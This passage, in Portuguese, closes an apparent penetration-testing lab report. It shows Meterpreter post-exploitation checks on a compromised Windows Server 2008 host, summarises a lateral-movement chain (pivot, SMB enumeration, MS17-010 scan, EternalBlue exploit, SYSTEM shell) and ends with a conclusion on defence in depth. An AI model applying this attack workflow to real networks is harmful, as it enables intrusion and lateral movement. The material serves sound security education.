Após a abertura da nova sessão, foi realizada validação do acesso.

**Comandos executados:**

```bash
meterpreter > sysinfo
meterpreter > getuid
meterpreter > ipconfig
```
**Resultado observado:**

```bash
Computer        : WIN-SERVER2008
OS              : Windows Server 2008 Enterprise
Architecture    : x64

Server username : NT AUTHORITY\SYSTEM

IPv4 Address    : 192.168.25.7
```
**Análise:**

Esses resultados confirmaram:

    
- Comprometimento total da Máquina B;
    
- Execução com privilégio máximo (SYSTEM);
    
- Confirmação do host alvo correto.

### Metodologia Completa da Exploração e Movimentação Lateral

O fluxo executado nesta etapa foi:

    
- Utilização do pivot estabelecido na Parte 1;
    
- Validação de conectividade com a Máquina B;
    
- Enumeração de serviços Windows;
    
- Identificação do SMB exposto;
    
- Verificação da vulnerabilidade MS17-010;
    
- Exploração remota via EternalBlue;
    
- Obtenção de sessão Meterpreter;
    
- Validação do comprometimento.

### Resumo Técnico

table[H]
\centering
Resumo da exploração e movimentação lateral
tabular|p4cm|p8cm|
\hline
**Etapa** & **Objetivo** 
 \hline
Validação ICMP & Confirmar alcance ao host 
 \hline
Enumeração & Identificar serviços Windows 
 \hline
Scanner MS17-010 & Confirmar vulnerabilidade 
 \hline
Exploit EternalBlue & Execução remota de código 
 \hline
Meterpreter & Obtenção de shell administrativa 
 \hline
Validação & Confirmar comprometimento da Máquina B 
 \hline
tabular
table

## Conclusão

A execução deste laboratório permitiu demonstrar, de forma prática e controlada, como um ataque pode evoluir progressivamente dentro de uma rede segmentada a partir do comprometimento inicial de um único host. O cenário mostrou que a exploração inicial não representa o objetivo final de um atacante, mas sim o ponto de partida para etapas posteriores que ampliam o impacto da intrusão.

Após o comprometimento da Máquina A, foi possível obter informações detalhadas sobre o sistema, identificar recursos internos, manter persistência no host comprometido e utilizá-lo como ponto de pivot para alcançar a rede interna. Esse processo evidenciou como técnicas de reconhecimento e manutenção de acesso são fundamentais para reduzir incertezas operacionais e garantir continuidade da exploração.

Posteriormente, o pivot estabelecido permitiu alcançar e comprometer a Máquina B, demonstrando na prática o conceito de movimentação lateral, em que um atacante utiliza um sistema já comprometido para expandir seu alcance dentro da infraestrutura. Esse tipo de cenário é frequentemente observado em incidentes reais, especialmente em ambientes com segmentação insuficiente ou serviços vulneráveis expostos internamente.

Os resultados obtidos reforçam a importância de estratégias defensivas em profundidade, incluindo segmentação de rede, atualização de sistemas, controle de privilégios, monitoramento de atividades anômalas e detecção de técnicas de persistência e movimentação lateral. Assim, o laboratório cumpriu seu objetivo ao demonstrar o ciclo completo de uma operação ofensiva em ambiente controlado, destacando como um comprometimento inicial pode evoluir para um incidente de maior impacto quando não há controles adequados de segurança.

## Capturas, imagens e binários preservados

- _- visual selection (20).png (39934 bytes; SHA-256 0201b3dc491045121a16f85b910ecea2a47d357e0530fb0f7939cf6c75163a85)
